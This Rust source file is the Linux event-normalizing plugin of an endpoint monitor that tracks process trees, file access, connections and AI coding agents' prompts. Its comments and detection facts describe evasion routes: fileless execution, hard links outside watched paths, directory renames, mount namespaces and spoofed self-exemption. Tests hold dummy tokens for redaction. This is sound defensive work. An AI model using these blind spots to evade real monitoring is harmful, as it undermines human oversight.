/// A record's place in the tree: the programs above `pid` (`parents`, with
/// their arguments, and `lineage`, without), each ending where the chain
/// does, and its `session`. The first process itself has none.
fn situate(out: &mut Map<String, Value>, pid: i64, ppid: i64, rec: &Map<String, Value>) {
    if pid > 1 {
        // when its parent started, if the tree has the process under it
        let started = known(pid).filter(|k| k.ppid == ppid).and_then(|k| k.pstart);
        let (above, end) = parents(ppid, started);
        let mut shown: Vec<String> = above
            .iter()
            .map(|k| match &k.command {
                Some(c) => format!("{} {c}", k.who()),
                None => k.who().to_string(),
            })
            .collect();
        shown.push(end.clone());
        out.insert("parents".into(), json!(shown));
        // who each is without its arguments, for the summary to tell the same
        // program run by the person from one run by a package's script
        let mut lineage: Vec<&str> = above.iter().map(Known::who).collect();
        lineage.push(&end);
        out.insert("lineage".into(), json!(lineage));
    }
    let (sid, who) = entry(pid);
    let mut session = json!({"id": sid.to_string(), "entry": who});
    // an agent's session is cut at the person's prompts and then into
    // pieces of its turn, any other by the clock
    let time = rec.get("time").and_then(Value::as_str);
    match turn(sid) {
        Some(t) => {
            session["window"] = json!(piece(&t, time));
            session["turn"] = json!(t);
        }
        None => {
            if let Some(w) = time.and_then(window) {
                session["window"] = json!(w);
            }
        }
    }
    // the job this is a run of: the pid is this run's, the job every run's
    if let Some(job) = known(pid).and_then(|k| k.job) {
        session["job"] = json!(job);
    }
    out.insert("session".into(), session);
}

/// A turn is summarized and judged this many seconds of its events at a
/// time: a long turn whole was fifty kilobytes with half its programs left
/// out, and its verdict came when it ended. Not finer: at thirty seconds a
/// nine-minute turn was twenty-three verdicts, each a chance to flag what
/// the last had passed.
const PIECE_SECS: i64 = 300;

/// Seconds since 1970 of an RFC 3339 time in UTC, to the second.
fn secs(t: &str) -> Option<i64> {
    let n = |r: std::ops::Range<usize>| t.get(r)?.parse::<i64>().ok();
    let (y, m, d) = (n(0..4)?, n(5..7)?, n(8..10)?);
    // days from the civil date (Howard Hinnant's algorithm)
    let y = if m <= 2 { y - 1 } else { y };
    let era = y.div_euclid(400);
    let yoe = y - era * 400;
    let doy = (153 * (if m > 2 { m - 3 } else { m + 9 }) + 2) / 5 + d - 1;
    let days = era * 146_097 + yoe * 365 + yoe / 4 - yoe / 100 + doy - 719_468;
    Some(days * 86_400 + n(11..13)? * 3600 + n(14..16)? * 60 + n(17..19)?)
}

/// The piece of the turn begun at `turn` that an event at `time` is in:
/// `<turn>+<n>`, by the event's own time, so a replay cuts as a live run does.
fn piece(turn: &str, time: Option<&str>) -> String {
    let n = time
        .and_then(secs)
        .zip(secs(turn))
        .map_or(0, |(at, began)| (at - began).max(0) / PIECE_SECS);
    format!("{turn}+{n:03}")
}

/// A session's turn lasts this long after its prompt, unless another comes:
/// what an agent runs for an hour was asked for once; what its program does
/// the next day was not.
const TURN_TTL_MS: u64 = 7_200_000;

/// The window of a session a person has prompted an agent in: the time of
/// their latest prompt, to the second. Records are summarized a window at a
/// time, so a prompt and everything the agent did until the next are one
/// summary (or several in a row, when it runs long), never a prompt in one
/// and the commands it caused in the next.
fn turn(sid: i64) -> Option<String> {
    match state::get(&format!("turn:{sid}")) {
        Ok(Some(Scalar::Str(t))) => Some(t),
        _ => None,
    }
}

/// A connection from the source (tcpdump's process-tagged packets): the
/// program that opened it as the tree knows it, else as tcpdump names it, in
/// its session like any event. A connection a system daemon made for an app
/// is the app's (`epid`), with the daemon as `via`.
fn connection(rec: &Map<String, Value>) -> Option<(Map<String, Value>, Norm)> {
    let c = rec.get("net")?;
    let tagged = |k: &str| c.get(k).and_then(Value::as_str).map(str::to_string);
    let pid = int_at(c, "/epid").or_else(|| int_at(c, "/pid"))?;
    if monitored(pid, now_of(rec)) {
        return None;
    }
    let named = tagged("eproc").or_else(|| tagged("proc"));
    let k = known(pid);
    let mut p = Map::new();
    p.insert("pid".into(), json!(pid));
    let ppid = k.as_ref().map_or(0, |k| k.ppid);
    match &k {
        Some(k) => {
            p.insert("ppid".into(), json!(k.ppid));
            p.insert("path".into(), json!(k.path));
            put(&mut p, "name", k.name.clone());
            put(&mut p, "script_sha256", k.script.clone());
            put(&mut p, "command", k.command.clone());
            put(&mut p, "package", k.package.clone());
        }
        // a process older than the log: the sensor's name for it
        None => put(&mut p, "name", named.clone()),
    }
    let mut out = Map::new();
    out.insert("event".into(), json!("connect"));
    out.insert("process".into(), Value::Object(p));
    situate(&mut out, pid, ppid, rec);
    if out["session"]["entry"] == "" {
        out["session"]["entry"] = json!(named.clone().unwrap_or_default());
    }
    let mut x = Map::new();
    for f in ["proto", "dst", "port", "host", "named_by"] {
        if let Some(v) = c.get(f) {
            x.insert(f.into(), v.clone());
        }
    }
    if c.get("epid").is_some() {
        put(&mut x, "via", tagged("proc"));
    }
    out.insert("connect".into(), Value::Object(x));
    let target = tagged("host").or_else(|| tagged("dst"));
    let mut n = Norm {
        actor: Some(k.map(|k| k.ident).or(named).unwrap_or_default()),
        kind: Some("connect".into()),
        principal: Some("none"),
        target,
        ..Norm::default()
    };
    // whose network the address is in, from the enrichment tables
    // (`_facts.ips`): a host name says what was asked for, not who answers
    if let Some(dst) = tagged("dst") {
        n.address("connect.dst", dst);
    }
    Some((out, n))
}

/// The state key the capture's own pid is kept under.
const MONITOR: &str = "monitor";

/// A line from the sensor, `{"monitor": {"pid": N}}`: tangent names its own
/// pid as it starts the sensor, and what it and everything under it does
/// (the sensor, what an `exec` sink runs) is left out from here on.
/// A packet capture piped to a socket is what a sniffer looks like, so the
/// judge flagged the capture itself in every run; a name or a command line
/// could not exempt it, since a look-alike is worth a flag.
///
/// The source builds every line it sends, so no program on the Mac can
/// write this one. The declaration is a record of the lake, with the
/// process and its parents, and of no session: in its session the judge
/// read tangent saying its own activity is left out as a program hiding
/// itself, and flagged each start of tangent. A config that feeds this
/// plugin from another source, a socket, lets whatever writes to that
/// source write this line too. One that names a pid the tree does not know
/// is not taken: it would be an exemption with no record of it, for
/// whatever takes the pid next. The latest declaration stands.
fn monitor(rec: &Map<String, Value>) -> Option<(Map<String, Value>, Norm)> {
    let pid = int_at(rec.get("monitor")?, "/pid").filter(|p| *p > 1)?;
    let k = known(pid)?;
    declare(pid, now_of(rec));
    let mut proc = Map::new();
    proc.insert("pid".into(), json!(pid));
    proc.insert("ppid".into(), json!(k.ppid));
    proc.insert("path".into(), json!(k.path));
    put(&mut proc, "name", k.name.clone());
    let mut out = Map::new();
    out.insert("event".into(), json!("monitor"));
    out.insert("process".into(), Value::Object(proc));
    situate(&mut out, pid, k.ppid, rec);
    // the lake's, not a session's: no summary has it, and no judge reads it
    out.remove("session");
    out.insert(
        "detail".into(),
        json!({"declared": "this process says it is the capture: what it and the programs under it do is left out of the records from here on"}),
    );
    let n = Norm {
        actor: Some(k.ident),
        kind: Some("monitor".into()),
        principal: Some("none"),
        ..Norm::default()
    };
    Some((out, n))
}

/// The capture's pid, and when that was written, kept as long as a row of
/// the tree.
fn declare(pid: i64, now: Option<i64>) {
    let _ = state::set(
        MONITOR,
        &Scalar::Str(format!("{pid}\t{}", now.unwrap_or(0))),
        Some(PROC_TTL_MS),
    );
}

/// Whether `pid` is the capture's own process or one under it. The
/// declaration is made once, at the capture's start, so it is written again
/// while the capture is seen at work ([`REFRESH_SECS`]).
fn monitored(mut pid: i64, now: Option<i64>) -> bool {
    let Ok(Some(Scalar::Str(m))) = state::get(MONITOR) else {
        return false;
    };
    let (m, written) = m.split_once('\t').unwrap_or((&m, ""));
    let Ok(m) = m.parse::<i64>() else {
        return false;
    };
    let written = written.parse::<i64>().unwrap_or(0);
    for _ in 0..PARENTS {
        if pid == m {
            if now.is_some_and(|now| now - written >= REFRESH_SECS) {
                declare(m, now);
            }
            return true;
        }
        match known(pid) {
            Some(k) if k.ppid > 1 => pid = k.ppid,
            _ => return false,
        }
    }
    false
}

/// A prompt kept to this many bytes: enough to say what was asked; a pasted
/// file is not the request.
const PROMPT_BYTES: usize = 4000;

/// A prompt from the source: what a person asked an AI coding agent,
/// as the agent's transcript records it. Endpoint Security shows what the
/// agent then ran and never why, so the prompt is a record in the session
/// the agent is in: `pids` names the agent's process, and the first of them
/// the tree knows places it. A prompt with no pid the tree knows (a session
/// no running agent holds) belongs to no session and is dropped.
fn prompt(rec: &Map<String, Value>) -> Option<(Map<String, Value>, Norm)> {
    let p = rec.get("prompt")?;
    let text = str_at(p, "/text").filter(|t| !t.trim().is_empty())?;
    let (pid, k) = p
        .get("pids")?
        .as_array()?
        .iter()
        .filter_map(Value::as_i64)
        .find_map(|pid| known(pid).map(|k| (pid, k)))?;
    let mut proc = Map::new();
    proc.insert("pid".into(), json!(pid));
    proc.insert("ppid".into(), json!(k.ppid));
    proc.insert("path".into(), json!(k.path));
    put(&mut proc, "name", k.name.clone());
    let mut out = Map::new();
    out.insert("event".into(), json!("prompt"));
    out.insert("process".into(), Value::Object(proc));
    situate(&mut out, pid, k.ppid, rec);
    // a prompt opens its session's next turn, and is the first record of it;
    // one typed while the agent worked adds to the turn under way
    let during = p["during"] == true;
    if during {
        // nothing to open
    } else if let (Some(at), Some(sid)) = (
        rec.get("time")
            .and_then(Value::as_str)
            .and_then(|t| t.get(..19)),
        out["session"]["id"].as_str().map(str::to_string),
    ) {
        let _ = state::set(
            &format!("turn:{sid}"),
            &Scalar::Str(at.to_string()),
            Some(TURN_TTL_MS),
        );
        out["session"]["window"] = json!(piece(at, Some(at)));
        out["session"]["turn"] = json!(at);
    }
    let mut end = text.len().min(PROMPT_BYTES);
    while !text.is_char_boundary(end) {
        end -= 1;
    }
    let mut x = Map::new();
    x.insert("text".into(), json!(&text[..end]));
    // `after`: what the agent last said before the prompt, its start and end
    for f in ["agent", "session", "cwd", "after"] {
        if let Some(v) = p.get(f).filter(|v| v.is_string()) {
            x.insert(f.into(), v.clone());
        }
    }
    if during {
        x.insert("during".into(), json!(true));
    }
    // sent by whatever started the agent (`claude -p`), not typed into it
    if p["headless"] == true {
        x.insert("headless".into(), json!(true));
    }
    out.insert("prompt".into(), Value::Object(x));
    let n = Norm {
        actor: Some(k.ident),
        kind: Some("prompt".into()),
        principal: Some("none"),
        ..Norm::default()
    };
    Some((out, n))
}

/// The record as a model reads it, and its `_norm`; None for an event that
/// is nobody's business.
fn finished(rec: &Map<String, Value>) -> Option<(Map<String, Value>, Norm)> {
    let event = rec.get("event")?.as_object()?;
    let (kind, body) = event.iter().next()?;
    let actor = proc_of(rec.get("process")?)?;

    // the tree first, whatever becomes of the event; a row that is of an
    // earlier process with this pid is as good as none
    let now = now_of(rec);
    let mine = known(actor.pid).filter(|k| !k.other(actor.start.as_deref()));
    // first seen: its parent is whoever has the parent's pid now
    let parent_started = |ppid: i64| known(ppid).and_then(|p| p.start).filter(|_| ppid > 1);
    match &mine {
        None => {
            let mut a = actor.clone();
            a.pstart = parent_started(a.ppid);
            remember(&a, None, now);
        }
        // known from a snapshot: now by its events too, under the parent
        // the snapshot saw if the first process has taken it since
        Some(k) if !k.seen => {
            let mut a = actor.clone();
            if a.ppid <= 1 && k.ppid > 1 {
                a.ppid = k.ppid;
            }
            a.pstart = parent_started(a.ppid);
            // what the snapshot said it was started to do
            a.name = k.name.clone();
            a.command = k.command.clone();
            remember(&a, None, now);
        }
        Some(k) => {
            // what started it has exited (the sensor goes on naming the
            // parent it was forked from, whoever has taken it since), and
            // is kept for as long as this is at work
            if k.ppid > 1 {
                if let Some(p) = known(k.ppid)
                    .filter(|p| p.written.is_none() && !p.other(k.pstart.as_deref()))
                {
                    hold(k.ppid, &p);
                }
            }
            keep(actor.pid, k, now);
        }
    }
    match kind.as_str() {
        "fork" => {
            if let Some(mut child) = proc_of(&body["child"]) {
                if let Some(k) = &mine {
                    child.name = k.name.clone();
                    child.script = k.script.clone();
                    child.command = k.command.clone();
                }
                child.pstart = actor.start.clone();
                let e = inherited(&actor, &child);
                // a job's run is its session: what a login or sshd under it
                // starts is a session of its own, and no part of the job
                if e.0 != child.pid {
                    child.job = mine.as_ref().and_then(|k| k.job.clone());
                }
                remember(&child, Some(&e), now);
            }
            return None;
        }
        "exit" => {
            if let Some(k) = mine {
                let mut gone = actor;
                gone.ppid = k.ppid;
                gone.name = k.name;
                gone.script = k.script;
                gone.command = k.command;
                gone.pstart = k.pstart;
                gone.job = k.job;
                store(&gone, k.entry.as_ref(), None, EXITED_TTL_MS);
            }
            return None;
        }
        _ => {}
    }
    // the parent the tree saw it forked from: when that exits, the first
    // process takes the child, and an event's ppid may say 1
    let first_ppid = |live: i64| match &mine {
        Some(k) if live <= 1 && k.ppid > 1 => k.ppid,
        _ => live,
    };

    // An exec's arguments, with the secrets given on them taken out before
    // anything is built from them: the record, and the name its children
    // carry as their parent.
    let args: Vec<String> = body
        .get("args")
        .and_then(Value::as_array)
        .map(|a| {
            let said: Vec<String> = a
                .iter()
                .map(|x| x.as_str().map_or_else(|| x.to_string(), str::to_string))
                .collect();
            // the program's own arguments: a password among them goes too
            secrets::argv(&said)
        })
        .unwrap_or_default();

    // An exec's process is the program that started, under the pid it took
    // over; the one that launched it is the first of its parents.
    let actor = match kind.as_str() {
        "exec" => {
            let mut target = proc_of(&body["target"])?;
            let args: Vec<&str> = args.iter().map(String::as_str).collect();
            let named = match (str_at(body, "/script/path"), interpreter(&target.path)) {
                // a `#!` file: its arguments follow it
                (Some(s), Some(i)) => {
                    let base = s.rsplit('/').next().unwrap_or(s);
                    let at = args
                        .iter()
                        .skip(1)
                        .position(|a| a.rsplit('/').next() == Some(base))
                        .map_or(1, |p| p + 2);
                    let shown = home(s).map(|(_, t)| t).unwrap_or(s.to_string());
                    Some((format!("{i} {shown}"), at, Some(s.to_string())))
                }
                _ => script_at(&target.path, &args, str_at(body, "/cwd/path")),
            };
            let from = named.as_ref().map_or(1, |(_, at, _)| *at);
            // the script's hash, where the sensor read the file it names
            target.script = named
                .as_ref()
                .and_then(|(_, _, file)| file.as_deref())
                .and_then(|file| body.get("hashes")?.get(file)?.as_str())
                .filter(|h| h.len() == 64 && h.bytes().all(|b| b.is_ascii_hexdigit()))
                .map(str::to_string);
            target.name = named.map(|(n, _, _)| n);
            target.command = command(&args, from);
            target.ppid = first_ppid(target.ppid);
            target.pstart = mine.as_ref().and_then(|k| k.pstart.clone());
            target.job = mine
                .as_ref()
                .and_then(|k| run_of(k, &target).or_else(|| k.job.clone()));
            // an exec keeps the process's session; an entry point that execs
            // (login's shell, a shell's `exec`) takes its new name
            let e = mine.and_then(|k| k.entry).map(|(pid, who)| {
                if pid == target.pid {
                    (pid, target.ident())
                } else {
                    (pid, who)
                }
            });
            // A terminal's shell is a session of its own: the program leads
            // a session (`setsid`) on a terminal, started by one that had
            // none (a terminal emulator, tmux's server, an editor's
            // terminal). One started from a terminal already is part of
            // what was typed there (`script`, an agent's command on a
            // terminal of its own), and stays in that session.
            let e = match target.sid == Some(target.pid) && target.tty.is_some() && actor.tty.is_none() {
                true => Some((target.pid, target.ident())),
                false => e,
            };
            remember(&target, e.as_ref(), now);
            target
        }
        _ => {
            let mut a = actor;
            a.ppid = first_ppid(a.ppid);
            // as the tree has it: from its exec, or from a snapshot, whose
            // path is `ps`'s and may be written another way
            let k = mine.filter(|k| k.path == a.path || !k.seen);
            a.name = k.as_ref().and_then(|k| k.name.clone());
            a.script = k.as_ref().and_then(|k| k.script.clone());
            a.command = k.and_then(|k| k.command);
            a
        }
    };

    // the capture's own programs: the tree knows them, the record does not
    if monitored(actor.pid, now) {
        return None;
    }

    let mut out = Map::new();
    out.insert("event".into(), json!(kind));
    let mut process = actor.json();
    // what it was started to do, on a record that is not its start: the
    // exec holds the whole command line, and a summary without the exec
    // (a later window, a process older than the log) has this of it
    if kind != "exec" {
        if let (Some(command), Some(p)) = (&actor.command, process.as_object_mut()) {
            p.insert("command".into(), json!(command));
        }
    }
    out.insert("process".into(), process);
    situate(&mut out, actor.pid, actor.ppid, rec);
    let mut n = Norm {
        actor: Some(job(&actor)),
        kind: Some(kind.clone()),
        principal: Some("none"), // a program, not a person the profile could know
        ..Norm::default()
    };
    let mut org = home(&actor.path).map(|(name, _)| name.to_string());

    // what the event touched, and whether that is worth a model's time
    let mut touched: Option<(String, Option<Group>)> = None;
    match kind.as_str() {
        "exec" => {
            let mut x = Map::new();
            if body.get("args").is_some() {
                x.insert("args".into(), cut_args(&json!(args)));
            }
            let cwd = str_at(body, "/cwd/path");
            org = org.or_else(|| cwd.and_then(home).map(|(name, _)| name.to_string()));
            put(&mut x, "cwd", cwd);
            put(&mut x, "script", str_at(body, "/script/path"));
            // how many variables there were: the sensor's count, which sends
            // only the kept ones
            let (env, sent) = environment(body.get("env"));
            let count = int_at(body, "/env_count").map_or(sent, |c| c as usize);
            x.insert("env_count".into(), json!(count));
            if !env.is_empty() {
                n.fact(
                    "steering_env",
                    "the environment sets code every process loads, where traffic goes, an AI agent's config or telemetry, or names the package script that is running",
                );
                x.insert("env".into(), Value::Object(env));
            }
            // the program, or the script an interpreter runs
            let script = str_at(body, "/script/path")
                .map(str::to_string)
                .or_else(|| {
                    actor
                        .name
                        .as_deref()
                        .and_then(|n| n.split_once(' '))
                        .map(|(_, p)| p.to_string())
                });
            if scratch(&actor.path) || script.as_deref().is_some_and(scratch) {
                n.fact(
                    "scratch_program",
                    "the program runs from a temporary, cache, download or node_modules directory",
                );
            }
            if actor.fileless {
                n.fact(
                    "fileless",
                    "the program was started from memory: it is a file in no directory",
                );
            } else if actor.package.is_none() {
                n.fact(
                    "unpackaged",
                    "no package manager installed the program: a person, a build or a script put it where it is",
                );
            }
            out.insert("exec".into(), Value::Object(x));
        }
        "open" => {
            let file = str_at(body, "/file/path")?.to_string();
            let write = int_at(body, "/fflag").unwrap_or(0) & FWRITE != 0;
            let g = group(&file)?;
            if !write && !g.read_matters() {
                return None;
            }
            out.insert("access".into(), json!(if write { "write" } else { "read" }));
            touched = Some((file, Some(g)));
        }
        "close" => {
            if !body["modified"].as_bool().unwrap_or(false) {
                return None;
            }
            let file = str_at(body, "/target/path")?.to_string();
            let g = group(&file)?;
            out.insert("modified".into(), json!(true));
            if body["truncated"] == true {
                out.insert("truncated".into(), json!(true));
            }
            touched = Some((file, Some(g)));
        }
        // the sensor's own line for a write it held: the lines that changed,
        // and no more of the file
        "edit" => {
            let file = str_at(body, "/target/path")?.to_string();
            let g = group(&file)?;
            let lines = |key: &str| -> Vec<String> {
                let said = body[key].as_array().into_iter().flatten();
                secrets::hidden(
                    &said
                        .filter_map(|l| l.as_str().map(str::to_string))
                        .collect::<Vec<_>>(),
                )
            };
            out.insert(
                "diff".into(),
                json!({ "added": lines("added"), "removed": lines("removed"), "cut": int_at(body, "/cut").unwrap_or(0) }),
            );
            touched = Some((file, Some(g)));
        }
        "create" => {
            let made = destination(body)?;
            // Another name for a file that is there (a hard link). Made
            // where a rule names it, it is a file made there. Made anywhere
            // else of a file a rule names, the file can from then on be read
            // and written by that name with no record: the record is of the
            // file, and says the name.
            let of = str_at(body, "/link_of");
            let (file, g) = match (group(&made), of.and_then(|of| Some((of, group(of)?)))) {
                (Some(g), _) => (made, g),
                (None, Some((of, g))) => {
                    n.fact(
                        "linked_elsewhere",
                        "the file was given another name outside the places that are watched, and what is done to it by that name is in no record",
                    );
                    out.insert("linked_as".into(), json!(made));
                    (of.to_string(), g)
                }
                (None, None) => return None,
            };
            if let Some(of) = of.filter(|of| *of != file) {
                out.insert("link_of".into(), json!(of));
            }
            touched = Some((file, Some(g)));
        }
        "unlink" => {
            let file = str_at(body, "/target/path")?.to_string();
            let g = group(&file)?;
            touched = Some((file, Some(g)));
        }
        "rename" => {
            let from = str_at(body, "/source/path")?.to_string();
            let to = destination(body)?;
            // a directory moved takes every file under it to another name,
            // or brings files to names a rule has, with no event on any
            let directory = body["directory"] == true;
            let holds = |p: &str| directory.then(|| paths::held(p)).flatten();
            let g = group(&to)
                .or_else(|| group(&from))
                .or_else(|| holds(&to))
                .or_else(|| holds(&from))?;
            if directory {
                n.fact(
                    "directory_moved",
                    "a directory was moved, and with it every file under it: what is then done to them is by other names",
                );
            }
            if body.pointer("/destination/existing_file").is_some() {
                n.fact(
                    "rename_over",
                    "the file was replaced by renaming another over it",
                );
            }
            out.insert("from".into(), json!(from));
            touched = Some((to, Some(g)));
        }
        // an event the sensor has that this does not know yet: as it came
        _ => {
            let mut detail = body.clone();
            if let Value::Object(m) = &mut detail {
                normkit::prune(m, &|k, _| k == "stat");
            }
            out.insert("detail".into(), normkit::shrink(&detail, DETAIL_BYTES));
        }
    }

    if let Some((file, g)) = touched {
        if let Some(g) = g {
            n.fact(g.key(), g.note());
        }
        // From a mount namespace of the program's own: the file is named
        // as this machine has it, and by what the program called it there.
        let theirs = ["/file", "/target", "/source", "/destination/existing_file"]
            .iter()
            .find_map(|at| body.pointer(at).filter(|f| f.get("seen_as").is_some() || f["namespace"] == true));
        if let Some(theirs) = theirs {
            put(&mut out, "seen_as", theirs["seen_as"].as_str());
            n.fact(
                "other_namespace",
                "the program reached the file in a mount namespace of its own, where it may have any name",
            );
        }
        org = org.or_else(|| home(&file).map(|(name, _)| name.to_string()));
        n.target = Some(file.clone());
        out.insert("file".into(), json!(file));
    }
    n.org = org;
    Some((out, n))
}

impl Guest for Component {
    fn metadata() -> Meta {
        Meta {
            name: "linux".to_string(),
            version: "0.1.0".to_string(),
        }
    }

    /// A line from the sensor: an `event` from a `process`; a connection;
    /// a process that was already running; or tangent naming itself. And a
    /// prompt, from the source.
    fn probe() -> Vec<Selector> {
        vec![
            Selector {
                any: Vec::new(),
                all: vec![
                    Pred::Has("event".to_string()),
                    Pred::Has("process.audit_token".to_string()),
                ],
                none: Vec::new(),
            },
            Selector {
                any: Vec::new(),
                all: vec![Pred::Has("net.dst".to_string())],
                none: Vec::new(),
            },
            Selector {
                any: Vec::new(),
                all: vec![Pred::Has("ps.pid".to_string())],
                none: Vec::new(),
            },
            Selector {
                any: Vec::new(),
                all: vec![Pred::Has("prompt.text".to_string())],
                none: Vec::new(),
            },
            Selector {
                any: Vec::new(),
                all: vec![Pred::Has("monitor.pid".to_string())],
                none: Vec::new(),
            },
        ]
    }

    fn process_logs(input: Vec<Logview>) -> Result<Vec<u8>, String> {
        let kit = factskit::kit(lookup);
        let mut out = Vec::new();
        for lv in input {
            let read = normkit::record(&lv.log())?;
            let made = if read.contains_key("ps") {
                snapshot(&read);
                None
            } else if read.contains_key("net") {
                connection(&read)
            } else if read.contains_key("prompt") {
                prompt(&read)
            } else if read.contains_key("monitor") {
                monitor(&read)
            } else {
                finished(&read)
            };
            if let Some((rec, n)) = made {
                // the sensor's `time`, and no `source`: the stamp is built, not read
                let mut stamp = Stamp::of(&read);
                if let Some(t) = read.get("time").and_then(Value::as_str) {
                    stamp.ts = t.to_string();
                }
                stamp.source = "linux".into();
                kit.write(&mut out, stamp, rec, n)?;
            }
        }
        Ok(out)
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    /// A command line as `ps` lists it: the script an interpreter runs and
    /// what follows it, whatever the process calls itself and whatever
    /// spaces its path holds, with a key taken out.
    #[test]
    fn a_listed_command_line_is_the_script_and_its_arguments() {
        assert_eq!(
            listed("/usr/local/bin/node", "node /srv/app/server.js --port 8080"),
            (
                Some("node /srv/app/server.js".into()),
                Some("--port 8080".into())
            )
        );
        // the path, spaces and all, is not an argument
        assert_eq!(
            listed(
                "/opt/My Editor/editor",
                "/opt/My Editor/editor --type=renderer"
            ),
            (None, Some("--type=renderer".into()))
        );
        // a login shell, as it names itself
        assert_eq!(listed("/usr/bin/bash", "-bash"), (None, None));
        let (_, command) = listed(
            "/usr/bin/curl",
            "curl -H ghp_examplesecretvalue0000000000000000 https://x.example",
        );
        assert_eq!(
            command.unwrap(),
            "-H ghp_[secret: 34 bytes] https://x.example"
        );
    }

    fn name(path: &str, args: &[&str], cwd: &str) -> Option<String> {
        script_name(path, args, Some(cwd)).map(|(n, _)| n)
    }

    #[test]
    fn a_turn_is_cut_into_pieces_by_its_events_times() {
        let turn = "2026-11-10T19:01:36";
        let at = |t: &str| piece(turn, Some(t));
        assert_eq!(at("2026-11-10T19:01:36.421Z"), "2026-11-10T19:01:36+000");
        assert_eq!(at("2026-11-10T19:06:35.999Z"), "2026-11-10T19:01:36+000");
        assert_eq!(at("2026-11-10T19:06:36.000Z"), "2026-11-10T19:01:36+001");
        assert_eq!(at("2026-11-10T19:10:46.000Z"), "2026-11-10T19:01:36+001");
        // across midnight, and an event the reader sent a moment early
        assert_eq!(
            piece("2026-11-10T23:59:50", Some("2026-11-11T00:04:55Z")),
            "2026-11-10T23:59:50+001"
        );
        assert_eq!(at("2026-11-10T19:01:35.000Z"), "2026-11-10T19:01:36+000");
        assert_eq!(secs("1970-01-02T00:00:01Z"), Some(86_401));
    }

    #[test]
    fn a_row_reads_back_as_it_was_written() {
        let mut p = proc_of(&json!({
            "audit_token": {"pid": 812},
            "ppid": 700,
            "executable": {"path": "/tmp/a\t\t\tI\t\t\tdpkg:coreutils\t\t1"},
            "start_time": "2026-03-02T10:00:00.250000000Z",
        }))
        .unwrap();
        p.name = Some("node ~/x/back\\slash\nline.js".into());
        p.script = Some("ab".repeat(32));
        let k = read_row(&row(&fields_of(&p, Some(&(700, "zsh".into())), Some(5)))).unwrap();
        assert_eq!(k.script, p.script);
        // a tab in a path is part of the path, not a package after it
        assert_eq!(k.path, p.path);
        assert_eq!(k.package, None);
        assert_eq!(k.name, p.name);
        assert_eq!(k.entry, Some((700, "zsh".to_string())));
        assert_eq!((k.ppid, k.written), (700, Some(5)));
        // the same pid started at another time is another process
        assert_eq!(k.start.as_deref(), Some("2026-03-02T10:00:00"));
        assert!(!k.other(Some("2026-03-02T10:00:00")));
        assert!(k.other(Some("2026-03-03T08:00:00")));
        assert!(!k.other(None));
        // a row from before the start and the escapes were kept
        let old = read_row("1\t/bin/zsh\t\t\t/bin/zsh\t\t\tdpkg:zsh").unwrap();
        assert_eq!(
            (old.path.as_str(), old.package.as_deref(), old.written),
            ("/bin/zsh", Some("dpkg:zsh"), None)
        );
        assert!(!old.other(Some("2026-03-03T08:00:00")));
        // and the job a process is a run of
        assert_eq!((&k.job, &old.job), (&None, &None));
        p.job = Some("1000/backup.service".into());
        let k = read_row(&row(&fields_of(&p, None, Some(5)))).unwrap();
        assert_eq!(k.job.as_deref(), Some("1000/backup.service"));
    }

    #[test]
    fn a_systemd_unit_is_its_user_and_name_and_a_single_start_is_none() {
        // systemd's child as the tree has it, before it becomes the unit's program
        let forked = |path: &str| {
            let p = proc_of(&json!({
                "audit_token": {"pid": 812, "euid": 0},
                "ppid": 1,
                "executable": {"path": path},
            }))
            .unwrap();
            read_row(&row(&fields_of(&p, None, Some(5)))).unwrap()
        };
        // the unit's program, in the cgroup systemd made for it
        let program = |cgroup: &str, uid: Option<i64>| {
            let mut p = proc_of(&json!({
                "audit_token": {"pid": 812},
                "ppid": 1,
                "executable": {"path": "/usr/bin/rsync"},
                "cgroup": cgroup,
            }))
            .unwrap();
            p.uid = uid;
            p
        };
        let systemd = forked("/usr/lib/systemd/systemd");
        let started = |cgroup: &str| run_of(&systemd, &program(cgroup, Some(0)));
        assert_eq!(
            started("/system.slice/backup.service").as_deref(),
            Some("0/backup.service")
        );
        // a user's own unit, from that user's manager
        assert_eq!(
            run_of(
                &systemd,
                &program(
                    "/user.slice/user-1000.slice/user@1000.service/app.slice/syncthing.service",
                    Some(1000)
                )
            )
            .as_deref(),
            Some("1000/syncthing.service")
        );
        assert_eq!(
            started("/system.slice/system-getty.slice/getty@tty1.service").as_deref(),
            Some("0/getty@tty1.service")
        );
        // names of one start: systemd-run's, and an instance named for a number
        assert_eq!(started("/system.slice/run-r3f2a9c0d1e2f4a5b8c7d6e5f4a3b2c1d.service"), None);
        assert_eq!(started("/system.slice/run-u42.service"), None);
        assert_eq!(
            started("/user.slice/user-1000.slice/user@1000.service/app.slice/app-x@0b000000-0700-0000-0000-000000000000.service"),
            None
        );
        // a login's scope and a terminal tab's are no unit that runs again
        assert_eq!(started("/user.slice/user-1000.slice/session-3.scope"), None);
        assert_eq!(started("/"), None);
        // more in it than a unit's name has
        assert_eq!(started("/system.slice/back up.service"), None);
        // not systemd's: started from a shell in the same cgroup, or by a
        // program at another path, or as a user that is not known
        assert_eq!(
            run_of(&forked("/usr/bin/bash"), &program("/system.slice/backup.service", Some(0))),
            None
        );
        assert_eq!(
            run_of(&forked("/tmp/systemd"), &program("/system.slice/backup.service", Some(0))),
            None
        );
        assert_eq!(run_of(&systemd, &program("/system.slice/backup.service", None)), None);
    }

    #[test]
    fn a_proxy_s_password_is_left_out() {
        assert_eq!(
            without_userinfo("http://dev:hunter2@proxy.example:8080/x"),
            "http://…@proxy.example:8080/x"
        );
        assert_eq!(
            without_userinfo("dev:hunter2@proxy.example:8080"),
            "…@proxy.example:8080"
        );
        assert_eq!(
            without_userinfo("http://proxy.example:8080"),
            "http://proxy.example:8080"
        );
        assert_eq!(without_userinfo("proxy.example:8080"), "proxy.example:8080");
    }

    /// The file a script's hash is looked up by is the one the sensor
    /// hashed: the argument as it is from the root, else under the working
    /// directory. A module and a line of code are no file.
    #[test]
    fn a_script_s_file_is_its_argument_under_the_working_directory() {
        let file = |path: &str, args: &[&str]| {
            script_at(path, args, Some("/home/a/x")).and_then(|(_, _, file)| file)
        };
        assert_eq!(
            file("/bin/bash", &["bash", "/home/a/bin/backup.sh", "--all"]).as_deref(),
            Some("/home/a/bin/backup.sh")
        );
        assert_eq!(
            file(
                "/usr/local/bin/node",
                &["node", "--require", "./pre.cjs", "./scripts/run.mjs"]
            )
            .as_deref(),
            Some("/home/a/x/scripts/run.mjs")
        );
        assert_eq!(
            file("/usr/bin/python3", &["python3", "-m", "http.server"]),
            None
        );
        assert_eq!(file("/bin/zsh", &["zsh", "-c", "ls"]), None);
    }

